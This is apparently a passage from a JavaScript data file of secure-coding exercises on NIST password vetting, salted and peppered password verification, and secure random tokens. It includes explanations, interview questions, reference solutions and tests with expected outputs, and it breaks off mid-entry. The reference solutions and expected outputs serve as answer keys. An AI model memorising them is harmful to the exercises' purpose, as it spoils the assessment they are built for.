  <li><strong>Shannon Character-Pool Entropy:</strong> <code>L * log2(poolSize)</code> estimates search space in bits (aiming for &gt;= 60–80 bits).</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Project Password Policy + Custom Microflow Breach Check',
        explanation: 'Default Mendix Project Security only validates simple regex character classes. Augmenting registration microflows with NIST 800-63B length, username-exclusion, and breached-password screening stops weak credential stuffing.'
      },
      interviewQuestion: {
        targetFirms: 'Okta, 1Password, Microsoft, Google',
        question: 'Why did NIST SP 800-63B drop mandatory special-character composition rules and forced 90-day rotation in favor of length + breached-password checks?',
        whatInterviewerExpects: 'Forced periodic rotation and arbitrary character classes produce predictable substitutions (`P@ssw0rd1` -> `P@ssw0rd2`) with low actual entropy, whereas long passphrases + k-anonymity HIBP breach lists maximize real attacker cost.',
        trapToAvoid: 'Repeating outdated PCI-v3 myths about forcing 90-day password expiration without suspicious activity.',
        modelAnswer: '<p>Research proved arbitrary complexity rules and forced 90-day resets lead humans to make tiny predictable increments (<code>Autumn2026!</code>). Modern NIST 800-63B prioritizes <strong>length</strong> (passphrases have far larger entropy than short mangled words), prohibits silent truncation, and screens against known breached password lists (like HaveIBeenPwned via k-anonymity SHA-1 prefix queries) plus user-context identifiers.</p>'
      },
      beginnerGuide: [
        "<h4>Why NIST SP 800-63B Password Guidance Changed</h4>",
        "<p>For decades, websites forced users into rules like \"8 characters, 1 uppercase, 1 symbol, change every 90 days.\" Humans responded predictably by picking <code>Summer2026!</code> and changing it to <code>Fall2026!</code>. Attackers know these patterns and crack them in seconds using rule-based dictionaries.</p>",
        "<h4>Real-World Attacks Without Modern Screening</h4>",
        "<p>Credential stuffing and password spraying tools replay billions of passwords leaked from past breaches (like Collection #1 or RockYou2024). If your signup page allows known breached passwords like <code>P@ssw0rd123!</code> just because it has uppercase and a symbol, attackers hijack new accounts on day one.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Enforce minimum length (8+, ideally 12+):</strong> Every extra character multiplies search space exponentially far more than forcing symbols.</li>",
        "  <li><strong>Block context-specific strings:</strong> Reject passwords containing the user email, username, or company/app name (e.g., <code>nexustrade</code>).</li>",
        "  <li><strong>Screen against breached password corpuses:</strong> Check whether the candidate appears in known breach lists (using k-anonymity prefix lookups in production).</li>",
        "  <li><strong>Never silently truncate &amp; drop forced 90-day resets:</strong> Only force resets on compromise evidence, and let users paste long passphrases from password managers.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Project Security password policies only verify character length and digit/symbol regex toggles. To enforce NIST 800-63B fully, Mendix teams add a custom Before-Commit or Registration Microflow checking breached password hashes and user-context substrings.",
        inFullStack: "Full-stack auth gateways run a synchronous NIST 800-63B validator (length, Unicode normalization, context exclusion, zxcvbn entropy) plus an async k-anonymity HaveIBeenPwned API check before hashing with Argon2id.",
        mentalBridge: "Move from \"checkbox complexity theater\" (1 uppercase + 1 symbol) to real entropy defense: generous length, zero personal context, and breached-corpus rejection."
      },
      realtimeExample: {
        title: "NexusTrade Trader Onboarding Password Policy Service",
        scenario: "During account registration and password changes, NexusTrade screens user passwords against personal identifiers and a local Bloom/HIBP k-anonymity breach checker before accepting the credential.",
        code: [
          "import crypto from 'node:crypto';",
          "",
          "export async function checkHibpBreachCount(password) {",
          "  const sha1 = crypto.createHash('sha1').update(password).digest('hex').toUpperCase();",
          "  const prefix = sha1.slice(0, 5);",
          "  const suffix = sha1.slice(5);",
          "",
          "  const res = await fetch(`https://api.pwnedpasswords.com/range/${prefix}`);",
          "  if (!res.ok) return 0; // Fail open on external API outage with telemetry alert",
          "  const body = await res.text();",
          "  const match = body.split('\\n').find((line) => line.startsWith(suffix + ':'));",
          "  return match ? parseInt(match.split(':')[1], 10) : 0;",
          "}"
        ].join('\n'),
        walkthrough: "This implements the <strong>k-anonymity model</strong>: NexusTrade only sends the first 5 hex characters of the SHA-1 hash over HTTPS—never the plaintext password or full hash—and matches the remaining 35-character suffix locally in memory."
      },
      interviewQuestions: [
        {
          targetFirms: "Okta, 1Password, Microsoft, Google",
          question: "Why did NIST SP 800-63B drop mandatory special-character composition rules and forced 90-day rotation in favor of length + breached-password checks?",
          whatInterviewerExpects: "Forced periodic rotation and arbitrary character classes produce predictable substitutions (`P@ssw0rd1` -> `P@ssw0rd2`) with low actual entropy, whereas long passphrases + k-anonymity HIBP breach lists maximize real attacker cost.",
          trapToAvoid: "Repeating outdated PCI-v3 myths about forcing 90-day password expiration without suspicious activity.",
          modelAnswer: "<p>Research proved arbitrary complexity rules and forced 90-day resets lead humans to make tiny predictable increments (<code>Autumn2026!</code>). Modern NIST 800-63B prioritizes <strong>length</strong> (passphrases have far larger entropy than short mangled words), prohibits silent truncation, and screens against known breached password lists (like HaveIBeenPwned via k-anonymity SHA-1 prefix queries) plus user-context identifiers.</p>"
        },
        {
          targetFirms: "1Password, Okta, Microsoft",
          question: "Why did legacy BCrypt implementations silently truncate passwords at 72 bytes, and how can that hurt NIST 800-63B passphrases?",
          whatInterviewerExpects: "BCrypt processes only the first 72 UTF-8 bytes; two passphrases sharing a 72-byte prefix hash identically, and users thinking they have a 100-char secret lose tail entropy unless pre-hashed or migrated to Argon2id.",
          trapToAvoid: "Assuming BCrypt accepts arbitrary-length passphrases natively without pre-hashing or length caps.",
          modelAnswer: "<p>Classic BCrypt ignores bytes beyond byte 72. If a user sets a 90-character passphrase whose unique words sit at the end, BCrypt truncates them! Either adopt <strong>Argon2id</strong> (no 72-byte cap) or pre-hash with HMAC/SHA-256 + Base64 before BCrypt—while taking care not to introduce null-byte truncation bugs.</p>"
        },
        {
          targetFirms: "Google, Cloudflare",
          question: "How do you check user passwords against HaveIBeenPwned without leaking plaintext or crackable hashes to a third-party API?",
          whatInterviewerExpects: "k-Anonymity range API: send only the 5-hex-char SHA-1 prefix (20 bits), receive all matching suffixes (~500 rows), and compare the full suffix locally.",
          trapToAvoid: "Sending the full SHA-1 or plaintext password to an external breach service.",
          modelAnswer: "<p>Use the <strong>k-anonymity range model</strong>: hash the password locally with SHA-1, transmit only the first 5 hex characters to the breach range endpoint, and match the remaining suffix locally in server RAM. The remote server sees only a 20-bit bucket shared by millions of passwords.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>evaluatePasswordStrength(password, userContext, breachedList)</code>.</p>
<ul>
  <li><code>userContext</code>: <code>{ username: string, email: string }</code></li>
  <li><code>breachedList</code>: array of known leaked lowercase passwords.</li>
  <li>Check rules:
    <ol>
      <li><code>minLengthOk</code>: <code>password.length &gt;= 12</code> (violation: <code>'TOO_SHORT'</code>)</li>
      <li><code>notBreached</code>: lowercase <code>password</code> is NOT in <code>breachedList</code> (violation: <code>'BREACHED_PASSWORD'</code>)</li>
      <li><code>noUserContext</code>: lowercase <code>password</code> does NOT include lowercase <code>username</code> (if length &gt;= 3) or lowercase email local-part before <code>@</code> (if length &gt;= 3) (violation: <code>'CONTAINS_USER_INFO'</code>)</li>
    </ol>
  </li>
  <li>Compute character pool size: +26 if <code>[a-z]</code>, +26 if <code>[A-Z]</code>, +10 if <code>[0-9]</code>, +32 if any other printable non-whitespace symbol; <code>entropyBits = pool > 0 ? Math.round(password.length * Math.log2(pool)) : 0</code>.</li>
</ul>
<p>Return <code>{ accepted: violations.length === 0 && entropyBits >= 60, entropyBits, violations }</code> (if <code>violations.length === 0 && entropyBits &lt; 60</code>, add <code>'LOW_ENTROPY'</code> to <code>violations</code>).</p>`,
      functionName: 'evaluatePasswordStrength',
      starterCode: `/**
 * @param {string} password
 * @param {{ username: string, email: string }} userContext
 * @param {string[]} breachedList
 */
function evaluatePasswordStrength(password, userContext, breachedList) {
  // Implement NIST 800-63B password vetting and entropy scorer
}`,
      referenceSolution: `function evaluatePasswordStrength(password, userContext, breachedList) {
  const violations = [];
  const lower = (password || '').toLowerCase();

  if ((password || '').length < 12) {
    violations.push('TOO_SHORT');
  }

  const breachSet = new Set((breachedList || []).map(p => p.toLowerCase()));
  if (breachSet.has(lower)) {
    violations.push('BREACHED_PASSWORD');
  }

  const uname = (userContext && userContext.username ? userContext.username : '').toLowerCase();
  const emailLocal = (userContext && userContext.email ? userContext.email.split('@')[0] : '').toLowerCase();
  if ((uname.length >= 3 && lower.includes(uname)) || (emailLocal.length >= 3 && lower.includes(emailLocal))) {
    violations.push('CONTAINS_USER_INFO');
  }

  let pool = 0;
  if (/[a-z]/.test(password)) pool += 26;
  if (/[A-Z]/.test(password)) pool += 26;
  if (/[0-9]/.test(password)) pool += 10;
  if (/[^a-zA-Z0-9\\s]/.test(password)) pool += 32;

  const entropyBits = pool > 0 ? Math.round(password.length * Math.log2(pool)) : 0;
  if (violations.length === 0 && entropyBits < 60) {
    violations.push('LOW_ENTROPY');
  }

  return {
    accepted: violations.length === 0,
    entropyBits,
    violations
  };
}`,
      hints: [
        'Compare case-insensitively when checking <code>breachedList</code>, <code>username</code>, and <code>email</code> local-part.',
        'Compute <code>pool</code> from the 4 character classes and derive <code>Math.round(password.length * Math.log2(pool))</code>.'
      ],
      tests: [
        {
          description: 'Accepts high-entropy passphrase free of user context and breach hits',
          input: ['correct-horse-battery-99', { username: 'varun', email: 'varun@nexustrade.io' }, ['password123456']],
          expected: { accepted: true, entropyBits: 146, violations: [] }
        },
        {
          description: 'Rejects breached password containing user info and short length',
          input: ['varun123', { username: 'varun', email: 'varun@nexustrade.io' }, ['varun123']],
          expected: {
            accepted: false,
            entropyBits: 41,
            violations: ['TOO_SHORT', 'BREACHED_PASSWORD', 'CONTAINS_USER_INFO']
          }
        },
        {
          description: 'Flags 12-char numeric PIN as LOW_ENTROPY despite passing length',
          input: ['482910472819', { username: 'alex', email: 'alex@acme.io' }, []],
          expected: {
            accepted: false,
            entropyBits: 40,
            violations: ['LOW_ENTROPY']
          }
        }
      ]
    },
    {
      id: 'sec-06',
      title: 'Salted & Peppered Key-Stretched Password Verifier',
      tier: 'Tier 1: Cryptographic Primitives & Secure Foundations',
      difficulty: 'Intermediate',
      xp: 125,
      conceptExplanation: `<h4>Defense-in-Depth: Per-User Salt + Application Pepper + Key Stretching</h4>
<p>Even if an attacker steals your entire PostgreSQL <code>users</code> table via SQL injection or backup leak, strong password storage prevents mass cracking:</p>
<ul>
  <li><strong>Per-User Random Salt:</strong> Stored alongside the hash in the DB (<code>salt</code>), ensuring two users with the same password produce completely different digests and destroying precomputed rainbow tables.</li>
  <li><strong>Secret Pepper:</strong> A server-side secret stored in KMS/environment variables—<em>never</em> in the database—mixed into the hash input so a raw database dump alone cannot even start offline cracking!</li>
  <li><strong>Key Stretching (Iterations):</strong> Iteratively hashing <code>N</code> rounds (e.g., PBKDF2-HMAC-SHA256 or Argon2id work factor) forces every attacker guess to pay <code>N</code>x compute cost, verified via constant-time equality.</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Bcrypt Salt + External Pepper Java Action',
        explanation: 'Mendix System.User hashes passwords with BCrypt (per-user salt). Adding an app-level Pepper secret from Environment Variables before hashing protects accounts even if a full DB backup is compromised.'
      },
      interviewQuestion: {
        targetFirms: '1Password, Auth0, Amazon, Stripe',
        question: 'Explain the exact difference between a Salt and a Pepper, where each is stored, and why both matter.',
        whatInterviewerExpects: 'Salt is public/unique per row and stored in DB to defeat rainbow tables and identical-password correlation; Pepper is a shared secret stored strictly outside the DB (KMS/HSM/env) so SQL injection / DB backup leaks cannot crack hashes offline.',
        trapToAvoid: 'Storing the pepper inside the same database table or reusing a static global salt.',
        modelAnswer: '<p>A <strong>salt</strong> is a unique random 16+ byte value stored in plaintext beside each user\'s password hash in PostgreSQL; it prevents rainbow tables and makes identical passwords look unique. A <strong>pepper</strong> is a secret cryptographic key stored strictly outside the database (HSM/KMS/app env); if attackers dump the database via SQLi or snapshot theft without compromising app secrets, offline brute-forcing fails.</p>'
      },
      beginnerGuide: [
        "<h4>Why Salting, Peppering &amp; Key Stretching Exist</h4>",
        "<p>If two users pick the same password and you hash it without a salt, both database rows store the exact same hash—instantly revealing shared passwords and letting attackers look up hashes in precomputed rainbow tables. Even with a random salt, a fast hash like SHA-256 lets stolen database dumps be cracked at billions of guesses per second on GPUs.</p>",
        "<h4>Real-World Breaches Without All Three Layers</h4>",
        "<p>In the LinkedIn (2012) and Adobe breaches, unsalted hashes or weak encryption allowed attackers to crack millions of accounts within days. Even salted hashes fall quickly if an attacker steals a DB backup without a separate application-level <strong>pepper</strong> stored in KMS/HSM.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Per-user random Salt:</strong> Generate 16+ unique random bytes per user and store them in the DB row next to the hash so identical passwords produce completely different hashes.</li>",
        "  <li><strong>Application Pepper:</strong> Mix in a secret key stored strictly outside the database (e.g., KMS/environment secret) so a pure SQL-injection or backup theft cannot test guesses offline.</li>",
        "  <li><strong>Key Stretching (PBKDF2 / Argon2id):</strong> Loop thousands of iterations (or megabytes of RAM) so every password guess is painfully slow for attackers while taking ~100ms at login.</li>",
        "  <li><strong>Constant-time verification:</strong> Compare the derived digest against the stored digest using constant-time equality.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix <code>System.User</code> hashes passwords with BCrypt (automatic per-user salt and cost factor). For high-security banking portals, teams wrap password input with an external Pepper retrieved from Mendix Cloud environment constants inside custom login Java Actions.",
        inFullStack: "Full-stack Node.js backends store Argon2id (or scrypt) password strings containing algorithm version, memory/time parameters, per-user salt, and hash, optionally keyed with an HMAC pepper stored in AWS KMS / Vault.",
        mentalBridge: "Salt protects against precomputation inside the DB; Key Stretching slows down GPUs; Pepper ensures a stolen DB snapshot alone is useless without app-tier secrets."
      },
      realtimeExample: {
        title: "NexusTrade Dual-Layer Pepper + Argon2id Credential Verifier",
        scenario: "During login, NexusTrade first wraps the user password with an app-tier HMAC pepper from Secrets Manager, then verifies the Argon2id hash stored in PostgreSQL.",
        code: [
          "import crypto from 'node:crypto';",
          "import argon2 from 'argon2';",
          "",
          "export async function verifyUserCredential(plaintextPassword, storedPhcHash) {",
          "  const pepper = process.env.AUTH_PEPPER_V2;",
          "  // HMAC with external pepper neutralizes offline DB-dump cracking",
          "  const peppered = crypto",
          "    .createHmac('sha256', pepper)",
          "    .update(plaintextPassword.normalize('NFKC'))",
          "    .digest('base64');",
          "",
          "  return argon2.verify(storedPhcHash, peppered);",
          "}"
        ].join('\n'),
        walkthrough: "Notice three production details: normalizing Unicode with <code>NFKC</code> avoids cross-OS encoding mismatches, HMAC-ing with the external pepper prevents offline cracking if PostgreSQL snapshots leak, and <code>argon2.verify</code> reads the salt and memory/time cost parameters embedded in the PHC string automatically."
      },
      interviewQuestions: [
        {
          targetFirms: "1Password, Auth0, Amazon, Stripe",
          question: "Explain the exact difference between a Salt and a Pepper, where each is stored, and why both matter.",
          whatInterviewerExpects: "Salt is public/unique per row and stored in DB to defeat rainbow tables and identical-password correlation; Pepper is a shared secret stored strictly outside the DB (KMS/HSM/env) so SQL injection / DB backup leaks cannot crack hashes offline.",
          trapToAvoid: "Storing the pepper inside the same database table or reusing a static global salt.",
          modelAnswer: "<p>A <strong>salt</strong> is a unique random 16+ byte value stored in plaintext beside each user's password hash in PostgreSQL; it prevents rainbow tables and makes identical passwords look unique. A <strong>pepper</strong> is a secret cryptographic key stored strictly outside the database (HSM/KMS/app env); if attackers dump the database via SQLi or snapshot theft without compromising app secrets, offline brute-forcing fails.</p>"
        },
        {
          targetFirms: "1Password, Auth0, Stripe",
          question: "How do you safely upgrade password hashes from PBKDF2 or low-cost BCrypt to Argon2id across millions of existing users without forcing everyone to reset passwords?",
          whatInterviewerExpects: "Transparent lazy migration at login: verify against legacy hash format, then immediately re-hash the plaintext password (still in memory) with Argon2id and update the DB row.",
          trapToAvoid: "Wrapping legacy hashes like <code>Argon2id(BCrypt(pw))</code> forever without migrating or forcing mass password resets.",
          modelAnswer: "<p>Use <strong>opportunistic re-hashing on login</strong>: store an algorithm prefix (e.g., PHC format) in the DB column. When a user logs in, verify with the legacy algorithm; once verified, immediately hash the plaintext password in memory using Argon2id and overwrite the DB hash. For dormant accounts, optionally wrap legacy hashes in Argon2id offline.</p>"
        },
        {
          targetFirms: "Amazon, Google",
          question: "How do you rotate a password pepper without locking out all users?",
          whatInterviewerExpects: "Tag each hash record with <code>pepperVersion</code> (e.g., <code>v1</code>, <code>v2</code>), verify using the matching key from KMS/env, and lazily re-hash under the newest pepper version upon login.",
          trapToAvoid: "Overwriting the old pepper secret in place before migrating stored hashes.",
          modelAnswer: "<p>Store a <code>pepper_version</code> column alongside the password hash. Keep old pepper versions readable in Secrets Manager during migration: verify with <code>pepper[row.pepper_version]</code>, then re-hash and update the row to the newest pepper version transparently during successful logins.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>verifySaltedPasswordHash(password, storedRecord, pepper)</code> using the provided <code>_hmacSha256Hex</code> helper.</p>
<ul>
  <li><code>storedRecord</code>: <code>{ salt: string, iterations: number, digestHex: string }</code></li>
  <li>Compute stretched digest deterministically:
    <ul>
      <li>Initialize <code>acc = _hmacSha256Hex(pepper, storedRecord.salt + ':' + password)</code></li>
      <li>Repeat <code>iterations - 1</code> more times: <code>acc = _hmacSha256Hex(pepper, acc + ':' + storedRecord.salt)</code> (for total <code>iterations &gt;= 1</code> rounds).</li>
    </ul>
  </li>
  <li>Compare <code>acc</code> against <code>storedRecord.digestHex</code> using constant-time bitwise XOR equality.</li>
</ul>
<p>Return <code>{ verified: boolean, computedDigest: string }</code>.</p>`,
      functionName: 'verifySaltedPasswordHash',
      starterCode: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Hex(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner)).map(b => b.toString(16).padStart(2, '0')).join('');
}

/**
 * @param {string} password
 * @param {{ salt: string, iterations: number, digestHex: string }} storedRecord
 * @param {string} pepper
 */
function verifySaltedPasswordHash(password, storedRecord, pepper) {
  // Implement stretched salt + pepper verification with constant-time compare
}`,
      referenceSolution: `function _utf8Bytes(str) {
  const b = [];
  for (let i = 0; i < str.length; i++) {
    let cp = str.codePointAt(i);
    if (cp > 0xffff) i++;
    if (cp <= 0x7f) b.push(cp);
    else if (cp <= 0x7ff) b.push(0xc0 | (cp >> 6), 0x80 | (cp & 0x3f));
    else if (cp <= 0xffff) b.push(0xe0 | (cp >> 12), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
    else b.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
  }
  return b;
}
function _sha256Bytes(inputBytes) {
  const K = [0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2];
  const H = [0x6a09e667,0xbb67ae85,0x3c6ef372,0xa54ff53a,0x510e527f,0x9b05688c,0x1f83d9ab,0x5be0cd19];
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  const bytes = inputBytes.slice(), bitLen = bytes.length * 8;
  bytes.push(0x80);
  while (bytes.length % 64 !== 56) bytes.push(0);
  const hi = Math.floor(bitLen / 0x100000000), lo = bitLen >>> 0;
  bytes.push((hi>>>24)&0xff,(hi>>>16)&0xff,(hi>>>8)&0xff,hi&0xff,(lo>>>24)&0xff,(lo>>>16)&0xff,(lo>>>8)&0xff,lo&0xff);
  const w = new Array(64);
  for (let off = 0; off < bytes.length; off += 64) {
    for (let i = 0; i < 16; i++) { const j = off + i*4; w[i] = ((bytes[j]<<24)|(bytes[j+1]<<16)|(bytes[j+2]<<8)|bytes[j+3])>>>0; }
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i-15],7)^rotr(w[i-15],18)^(w[i-15]>>>3);
      const s1 = rotr(w[i-2],17)^rotr(w[i-2],19)^(w[i-2]>>>10);
      w[i] = (w[i-16]+s0+w[i-7]+s1)>>>0;
    }
    let [a,b,c,d,e,f,g,h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e,6)^rotr(e,11)^rotr(e,25), ch = (e&f)^(~e&g), t1 = (h+S1+ch+K[i]+w[i])>>>0;
      const S0 = rotr(a,2)^rotr(a,13)^rotr(a,22), maj = (a&b)^(a&c)^(b&c), t2 = (S0+maj)>>>0;
      h=g; g=f; f=e; e=(d+t1)>>>0; d=c; c=b; b=a; a=(t1+t2)>>>0;
    }
    H[0]=(H[0]+a)>>>0; H[1]=(H[1]+b)>>>0; H[2]=(H[2]+c)>>>0; H[3]=(H[3]+d)>>>0;
    H[4]=(H[4]+e)>>>0; H[5]=(H[5]+f)>>>0; H[6]=(H[6]+g)>>>0; H[7]=(H[7]+h)>>>0;
  }
  const out = [];
  for (const word of H) out.push((word>>>24)&0xff,(word>>>16)&0xff,(word>>>8)&0xff,word&0xff);
  return out;
}
function _hmacSha256Hex(secret, message) {
  let k = _utf8Bytes(secret);
  if (k.length > 64) k = _sha256Bytes(k);
  const pk = new Array(64).fill(0);
  for (let i = 0; i < k.length; i++) pk[i] = k[i];
  const inner = _sha256Bytes(pk.map(b => b ^ 0x36).concat(_utf8Bytes(message)));
  return _sha256Bytes(pk.map(b => b ^ 0x5c).concat(inner)).map(b => b.toString(16).padStart(2, '0')).join('');
}

function verifySaltedPasswordHash(password, storedRecord, pepper) {
  let acc = _hmacSha256Hex(pepper, storedRecord.salt + ':' + password);
  for (let i = 1; i < storedRecord.iterations; i++) {
    acc = _hmacSha256Hex(pepper, acc + ':' + storedRecord.salt);
  }
  const target = storedRecord.digestHex || '';
  let diff = acc.length ^ target.length;
  const maxLen = Math.max(acc.length, target.length);
  for (let i = 0; i < maxLen; i++) {
    const ca = acc.length > 0 ? acc.charCodeAt(i % acc.length) : 0;
    const cb = target.length > 0 ? target.charCodeAt(i % target.length) : 0;
    diff |= ca ^ cb;
  }
  return { verified: diff === 0, computedDigest: acc };
}`,
      hints: [
        'Run round 1 as <code>_hmacSha256Hex(pepper, salt + ":" + password)</code>, then stretch for <code>iterations - 1</code> more rounds mixing <code>acc + ":" + salt</code>.',
        'Use constant-time XOR comparison against <code>storedRecord.digestHex</code>.'
      ],
      tests: [
        {
          description: 'Verifies matching stretched salt+pepper password digest accurately',
          input: [
            'Nexus!2026',
            {
              salt: 's1',
              iterations: 3,
              digestHex: '75594d2d8fa576410bc57cc2d320b3a801b2f65c7993294ec2e1aceb52253c9c'
            },
            'pepper-key'
          ],
          expected: {
            verified: true,
            computedDigest: '75594d2d8fa576410bc57cc2d320b3a801b2f65c7993294ec2e1aceb52253c9c'
          }
        },
        {
          description: 'Rejects wrong password while returning newly stretched digest',
          input: [
            'WrongPass',
            {
              salt: 's1',
              iterations: 3,
              digestHex: '75594d2d8fa576410bc57cc2d320b3a801b2f65c7993294ec2e1aceb52253c9c'
            },
            'pepper-key'
          ],
          expected: {
            verified: false,
            computedDigest: 'e49af3137a3cd341e9ec2b5f212cbeb8ae9a26106eddb0ce9218e442b021a3c3'
          }
        },
        {
          description: 'Rejects mismatched server pepper even when password and salt match',
          input: [
            'alpha',
            {
              salt: 's9',
              iterations: 1,
              digestHex: 'e4c3a54f3c6fa63294f30c045214aa7a2456df0dcb2a9be1af272208a790624d'
            },
            'wrong-pepper'
          ],
          expected: {
            verified: false,
            computedDigest: 'ea8013a52ecccfc12179016e5e346b6c48f327567c57bbb95ce1d9eb8be23541'
          }
        }
      ]
    },
    {
      id: 'sec-07',
      title: 'CSPRNG vs Predictable Token Entropy Auditor',
      tier: 'Tier 1: Cryptographic Primitives & Secure Foundations',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Why <code>Math.random()</code> &amp; Sequential IDs Break Session Tokens</h4>
<p>V8's <code>Math.random()</code> uses a fast non-cryptographic xorshift128+ PRNG: observing just a few outputs allows an attacker to solve its internal 128-bit state and predict <strong>every future session token, password-reset link, and CSRF token</strong>!</p>
<p>Security tokens MUST originate from OS entropy (<code>crypto.getRandomValues()</code> / <code>crypto.randomBytes(32)</code>) carrying at least <strong>128 bits</strong> (preferably 256 bits) of true cryptographic unpredictability, free of sequential increments or timestamp prefixes.</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: java.security.SecureRandom vs java.util.Random / AutoNumber',
        explanation: 'Using Mendix AutoNumber or java.util.Random for password reset or API keys lets attackers enumerate neighboring accounts trivially. Always use java.security.SecureRandom (or CommunityCommons RandomString) with >=128 bits.'
      },
      interviewQuestion: {
        targetFirms: 'Stripe, Bugcrowd, HackerOne, Google',
        question: 'Why are `UUIDv4` (`Math.random` fallback), `UUIDv1` (timestamp+MAC), and `Math.random().toString(36)` dangerous for password reset or API bearer tokens?',
